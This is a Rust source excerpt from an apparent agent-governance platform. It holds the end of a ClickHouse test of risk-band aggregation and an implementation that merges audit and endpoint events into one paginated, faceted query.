        fn stub_schema_store() -> Arc<agentum_identity::tenant_schema::store::PgAgentSchemaStore> {
            static D: std::sync::OnceLock<()> = std::sync::OnceLock::new();
            D.get_or_init(sqlx::any::install_default_drivers);
            let pool = sqlx::any::AnyPoolOptions::new()
                .max_connections(1)
                .connect_lazy(&crate::store::stub_pg_url())
                .expect("lazy");
            agentum_identity::tenant_schema::store::PgAgentSchemaStore::new(pool)
        }
        fn stub_tier_resolver() -> Arc<agentum_core::tenant_tier_resolver::TenantTierResolver> {
            static D: std::sync::OnceLock<()> = std::sync::OnceLock::new();
            D.get_or_init(sqlx::any::install_default_drivers);
            let pool = sqlx::postgres::PgPoolOptions::new()
                .max_connections(1)
                .connect_lazy(&crate::store::stub_pg_url())
                .expect("lazy");
            agentum_core::tenant_tier_resolver::TenantTierResolver::new(
                pool,
                16,
                std::time::Duration::from_secs(60),
            )
        }
        fn stub_agents() -> Arc<agentum_core::agent_resolver::AgentResolver> {
            static D: std::sync::OnceLock<()> = std::sync::OnceLock::new();
            D.get_or_init(sqlx::any::install_default_drivers);
            let pool = sqlx::postgres::PgPoolOptions::new()
                .max_connections(1)
                .connect_lazy(&crate::store::stub_pg_url())
                .expect("lazy");
            agentum_core::agent_resolver::AgentResolver::new(
                pool,
                16,
                std::time::Duration::from_secs(60),
            )
        }
        fn stub_devices() -> Arc<agentum_core::device_resolver::DeviceResolver> {
            static D: std::sync::OnceLock<()> = std::sync::OnceLock::new();
            D.get_or_init(sqlx::any::install_default_drivers);
            let pool = sqlx::postgres::PgPoolOptions::new()
                .max_connections(1)
                .connect_lazy(&crate::store::stub_pg_url())
                .expect("lazy");
            agentum_core::device_resolver::DeviceResolver::new(
                pool,
                16,
                std::time::Duration::from_secs(60),
            )
        }

        let bootstrap = ClickHouseAuditStore::new(
            &url,
            "default",
            stub_schema_store(),
            stub_agents(),
            stub_devices(),
            Arc::new(agentum_core::UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        bootstrap
            .client
            .query(&format!("CREATE DATABASE IF NOT EXISTS {db}"))
            .execute()
            .await
            .expect("create test database");

        let store = ClickHouseAuditStore::new(
            &url,
            &db,
            stub_schema_store(),
            stub_agents(),
            stub_devices(),
            Arc::new(agentum_core::UsageEmitter::disabled()),
            stub_tier_resolver(),
        );
        // Ensure `audit_events` schema (including the four new risk columns).
        store.ensure_schema().await.expect("ensure_schema");

        let tenant = Uuid::new_v4();
        let workspace = Uuid::new_v4();
        let proj_critical = Uuid::new_v4();
        let proj_high = Uuid::new_v4();

        // Insert two rows directly via SQL so we can populate severity_band.
        // Using INSERT ... VALUES with positional ?-binds (clickhouse-rs style).
        // HARNESS-1: `timestamp_micros` was in this column list but
        // `ensure_schema()` has never created such a column (the table carries
        // `ts DateTime` + `log_timestamp Nullable(DateTime64(3))`). The insert
        // therefore always failed with NO_SUCH_COLUMN_IN_TABLE — invisible while
        // the whole test was skipped by the broken Postgres stub.
        let insert_sql = "INSERT INTO audit_events \
            (event_id, event_type, ts, tenant_id, workspace_id, project_id, \
             agent_id, session_id, actor, tool, resource, outcome, \
             risk_score, detail, user_id, user_email, user_trust, resource_id, trace_id, \
             policy_hash, advice, decision_source, target_tenant_id, severity_band) \
            VALUES \
            (generateUUIDv4(), 'policy_evaluated', now(), ?, ?, ?, \
             '', '', 'test', '', '', 'allow', \
             0.9, '{}', '', '', '', '', '', \
             '', '', '', '', 'critical'), \
            (generateUUIDv4(), 'policy_evaluated', now(), ?, ?, ?, \
             '', '', 'test', '', '', 'allow', \
             0.6, '{}', '', '', '', '', '', \
             '', '', '', '', 'high')";

        store
            .client
            .query(insert_sql)
            .bind(tenant)
            .bind(workspace)
            .bind(proj_critical)
            .bind(tenant)
            .bind(workspace)
            .bind(proj_high)
            .execute()
            .await
            .expect("seed rows");

        // Brief wait for ClickHouse async insert to become visible.
        tokio::time::sleep(std::time::Duration::from_millis(200)).await;

        let now = Utc::now();
        let agg = store
            .query_risk_aggregates(RiskAggregateFilter {
                tenant_id: tenant,
                scope: RiskScope::Workspace,
                parent_id: Some(workspace),
                since: now - chrono::Duration::hours(1),
                until: now + chrono::Duration::minutes(1),
                project_kind: None,
            })
            .await
            .expect("query_risk_aggregates must succeed");

        assert_eq!(
            agg.overall_band,
            RiskBand::Critical,
            "overall_band must be Critical (worst-band-wins over children)"
        );
        assert_eq!(agg.children.len(), 2, "expect exactly 2 project children");
        assert_eq!(
            agg.children[0].band,
            RiskBand::Critical,
            "first child (worst) must be Critical"
        );
        assert_eq!(
            agg.children[1].band,
            RiskBand::High,
            "second child must be High"
        );

        // Clean up.
        bootstrap
            .client
            .query(&format!("DROP DATABASE IF EXISTS {db}"))
            .execute()
            .await
            .ok();
    }
}

// ───── R12b (issue #4) — unified events query ───────────────────────────────

#[derive(clickhouse::Row, serde::Deserialize)]
struct UnifiedFacetRow {
    k: String,
    c: u64,
}

impl ClickHouseAuditStore {
    async fn unified_count(&self, sql: String, binds: &[String]) -> Result<u64, AgentumError> {
        let mut q = self.client.query(&sql);
        for b in binds {
            q = q.bind(b.as_str());
        }
        q.fetch_one::<u64>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("unified count: {e}")))
    }

    async fn unified_facet(
        &self,
        table: &str,
        expr: &str,
        conds: &[String],
        binds: &[String],
    ) -> Result<Vec<crate::unified::FacetBucket>, AgentumError> {
        let sql = format!(
            "SELECT toString({expr}) AS k, count() AS c FROM {table} WHERE {} \
             GROUP BY k ORDER BY c DESC LIMIT {}",
            conds.join(" AND "),
            crate::unified::FACET_LIMIT
        );
        let mut q = self.client.query(&sql);
        for b in binds {
            q = q.bind(b.as_str());
        }
        let rows = q
            .fetch_all::<UnifiedFacetRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(format!("unified facet: {e}")))?;
        Ok(rows
            .into_iter()
            .map(|r| crate::unified::FacetBucket {
                value: r.k,
                count: r.c,
                label: None,
            })
            .collect())
    }
}

fn unified_from_audit(ev: AuditEvent) -> crate::unified::UnifiedEvent {
    use crate::unified::{audit_summary, Cursor, Plane, UnifiedEvent};
    let event_type = serde_json::to_value(&ev.event_type)
        .ok()
        .and_then(|v| v.as_str().map(str::to_string))
        .unwrap_or_default();
    let id = ev.event_id.to_string();
    let device_id = ev.detail["device_id"].as_str().map(str::to_string);
    let reason = ev.detail["reason"].as_str().map(str::to_string);
    let opt = |s: &str| (!s.is_empty()).then(|| s.to_string());
    UnifiedEvent {
        cursor: Cursor::of(ev.ts, &id).encode(),
        summary: audit_summary(&event_type, &ev.tool, &ev.outcome, &ev.detail),
        plane: Plane::of_audit_row(&ev.decision_source, &event_type),
        id,
        ts: ev.ts,
        event_type,
        outcome: ev.outcome.clone(),
        agent_id: opt(&ev.agent_id),
        agent_name: None,
        device_id,
        device_name: None,
        workspace_name: None,
        project_name: None,
        session_id: opt(&ev.session_id),
        workspace_id: ev.workspace_id.clone(),
        project_id: ev.project_id.clone(),
        tool: opt(&ev.tool),
        resource: opt(&ev.resource),
        reason,
        risk_score: Some(ev.risk_score),
        severity: ev
            .severity
            .as_ref()
            .and_then(|s| serde_json::to_value(s).ok())
            .and_then(|v| v.as_str().map(str::to_ascii_lowercase)),
        decision_source: opt(&ev.decision_source),
        policy_hash: opt(&ev.policy_hash),
        advice: (!ev.advice.is_empty()).then(|| ev.advice.join("; ")),
        user_email: ev.user_email.clone().filter(|e| !e.is_empty()),
        trace_id: ev.trace_id.clone().filter(|t| !t.is_empty()),
        raw: ev.detail,
    }
}

fn unified_from_endpoint(row: EndpointAuditRow) -> crate::unified::UnifiedEvent {
    use crate::unified::{endpoint_outcome, endpoint_view, Cursor, Plane, UnifiedEvent};
    let payload: serde_json::Value =
        serde_json::from_str(&row.payload).unwrap_or(serde_json::Value::Null);
    let view = endpoint_view(&row.kind, &payload);
    let id = row.event_id.to_string();
    let nil = uuid::Uuid::nil();
    UnifiedEvent {
        cursor: Cursor::of(row.occurred_at, &id).encode(),
        outcome: endpoint_outcome(&row.kind, &payload),
        summary: view.summary,
        plane: Plane::Endpoint,
        id,
        ts: row.occurred_at,
        event_type: row.kind.clone(),
        agent_id: (row.agent_id != nil).then(|| row.agent_id.to_string()),
        agent_name: None,
        device_id: (row.device_id != nil).then(|| row.device_id.to_string()),
        device_name: None,
        workspace_name: None,
        project_name: None,
        session_id: payload["session_id"].as_str().map(str::to_string),
        workspace_id: row.workspace_id.map(|w| w.to_string()),
        project_id: row.project_id.map(|p| p.to_string()),
        tool: view.tool,
        resource: view.resource,
        reason: view.reason,
        risk_score: None,
        severity: (!row.severity.is_empty()).then(|| row.severity.to_ascii_lowercase()),
        decision_source: Some("endpoint".into()),
        policy_hash: None,
        advice: None,
        user_email: None,
        trace_id: None,
        raw: payload,
    }
}

#[async_trait]
impl crate::unified::UnifiedEventStore for ClickHouseAuditStore {
    async fn query_unified(
        &self,
        q: &crate::unified::UnifiedQuery,
    ) -> Result<crate::unified::UnifiedPage, AgentumError> {
        use crate::unified::*;
        q.validate()?;
        let limit = q.effective_limit();
        let fetch = limit + 1;
        let live = q.after.is_some();
        let dir = if live { "ASC" } else { "DESC" };
        // Dimension filters: same shape/cap guard + column probe as the
        // legacy feed, BEFORE any SQL is built.
        let dim_map: HashMap<String, String> =
            q.dim.iter().map(|(k, v)| (k.clone(), v.clone())).collect();
        validate_dim_filters(&dim_map)?;
        for key in q.dim.keys() {
            self.ensure_dim_column_exists(key).await?;
        }

        let (a_conds, a_text) = audit_conditions(q);
        let (e_conds, e_text) = endpoint_conditions(q);
        // Device lifecycle rows in `audit_events` are endpoint-plane, so the
        // audit leg runs for every plane filter (its WHERE narrows by plane).
        let audit_on = q.wants(Plane::Sdk) || q.wants(Plane::Proxy) || q.wants(Plane::Endpoint);
        let endpoint_on = q.wants(Plane::Endpoint);
        let _ = (a_text, e_text);
        let a_binds = audit_binds(q);
        let e_binds = endpoint_binds(q);
        let a_bind: &[String] = &a_binds;
        let e_bind: &[String] = &e_binds;

        let with_key = |conds: &[String], key: Option<String>| -> String {
            let mut c = conds.to_vec();
            if let Some(k) = key {
                c.push(k);
            }
            c.join(" AND ")
        };

        let audit_page = async {
            if !audit_on {
                return Ok::<_, AgentumError>(Vec::new());
            }
            let sql = format!(
                "SELECT ?fields FROM audit_events WHERE {} ORDER BY ts {dir}, event_id {dir} LIMIT {fetch}",
                with_key(&a_conds, audit_keyset(q))
            );
            let mut cq = self.client.query(&sql);
            for b in a_bind {
                cq = cq.bind(b.as_str());
            }
            let rows = cq
                .fetch_all::<ClickHouseAuditRow>()
                .await
                .map_err(|e| AgentumError::AuditQuery(format!("unified audit leg: {e}")))?;
            rows.into_iter()
                .map(|r| AuditEvent::try_from(r).map(unified_from_audit))
                .collect::<Result<Vec<_>, _>>()
        };
        let endpoint_page = async {
            if !endpoint_on {
                return Ok::<_, AgentumError>(Vec::new());
            }
            let sql = format!(
                "SELECT ?fields FROM endpoint_audit_events WHERE {} \
                 ORDER BY occurred_at {dir}, event_id {dir} LIMIT {fetch}",
                with_key(&e_conds, endpoint_keyset(q))
            );
            let mut cq = self.client.query(&sql);
            for b in e_bind {
                cq = cq.bind(b.as_str());
            }
            let rows: Vec<EndpointAuditRowWire> = cq
                .fetch_all::<EndpointAuditRowWire>()
                .await
                .map_err(|e| AgentumError::AuditQuery(format!("unified endpoint leg: {e}")))?;
            Ok(rows
                .into_iter()
                .map(|w| unified_from_endpoint(EndpointAuditRow::from(w)))
                .collect())
        };
        let totals = async {
            if live {
                return Ok::<u64, AgentumError>(0);
            }
            let a = if audit_on {
                self.unified_count(
                    format!(
                        "SELECT count() FROM audit_events WHERE {}",
                        a_conds.join(" AND ")
                    ),
                    a_bind,
                )
                .await?
            } else {
                0
            };
            let e = if endpoint_on {
                self.unified_count(
                    format!(
                        "SELECT count() FROM endpoint_audit_events WHERE {}",
                        e_conds.join(" AND ")
                    ),
                    e_bind,
                )
                .await?
            } else {
                0
            };
            Ok(a + e)
        };
        let facets = async {
            if !q.facets || live {
                return Ok::<Option<Facets>, AgentumError>(None);
            }
            let aa = |expr: &'static str| {
                let conds = a_conds.clone();
                async move {
                    if audit_on {
                        self.unified_facet("audit_events", expr, &conds, a_bind)
                            .await
                    } else {
                        Ok(Vec::new())
                    }
                }
            };
            let ee = |expr: String| {
                let conds = e_conds.clone();
                async move {
                    if endpoint_on {
                        self.unified_facet("endpoint_audit_events", &expr, &conds, e_bind)
                            .await
                    } else {
                        Ok(Vec::new())
                    }
                }
            };
            let (a_type, a_out, a_agent, a_plane, a_sev, e_type, e_out, e_agent, e_dev, e_sev) =
                tokio::try_join!(
                    aa("event_type"),
                    aa("outcome"),
                    aa("agent_id"),
                    aa(crate::unified::AUDIT_PLANE_SQL),
                    aa("lower(ifNull(severity, ''))"),
                    ee("kind".into()),
                    ee(endpoint_outcome_sql().to_string()),
                    ee("if(agent_id = toUUID('00000000-0000-0000-0000-000000000000'), '', toString(agent_id))".into()),
                    ee("toString(device_id)".into()),
                    ee("lower(severity)".into()),
                )?;
            let endpoint_total: u64 = e_type.iter().map(|b| b.count).sum();
            let mut plane = a_plane;
            if endpoint_total > 0 {
                plane.push(FacetBucket {
                    value: "endpoint".into(),
                    count: endpoint_total,
                    label: None,
                });
            }
            let lim = FACET_LIMIT as usize;
            Ok(Some(Facets {
                plane: merge_buckets(vec![plane], lim),
                event_type: merge_buckets(vec![a_type, e_type], lim),
                outcome: merge_buckets(vec![a_out, e_out], lim),
                agent: merge_buckets(vec![a_agent, e_agent], lim),
                device: merge_buckets(vec![e_dev], lim),
                severity: merge_buckets(vec![a_sev, e_sev], lim),
            }))
        };

        let (a, e, total, facets) = tokio::try_join!(audit_page, endpoint_page, totals, facets)?;
        let fetched = a.len() + e.len();
        let mut events = if live {
            // Oldest-first after the cursor; keep the `limit` oldest, then
            // present newest-first like every other page.
            let mut m = merge_desc(a, e, usize::MAX);
            m.reverse();
            m.truncate(limit as usize);
            m.reverse();
            m
        } else {
            merge_desc(a, e, limit as usize)
        };
        events.shrink_to_fit();
        let next_cursor = (!live && fetched > limit as usize)
            .then(|| events.last().map(|ev| ev.cursor.clone()))
            .flatten();
        let head_cursor = events
            .first()
            .map(|ev| ev.cursor.clone())
            .or_else(|| q.after.as_ref().map(Cursor::encode));
        Ok(UnifiedPage {
            events,
            next_cursor,
            head_cursor,
            total,
            facets,
        })
    }
}
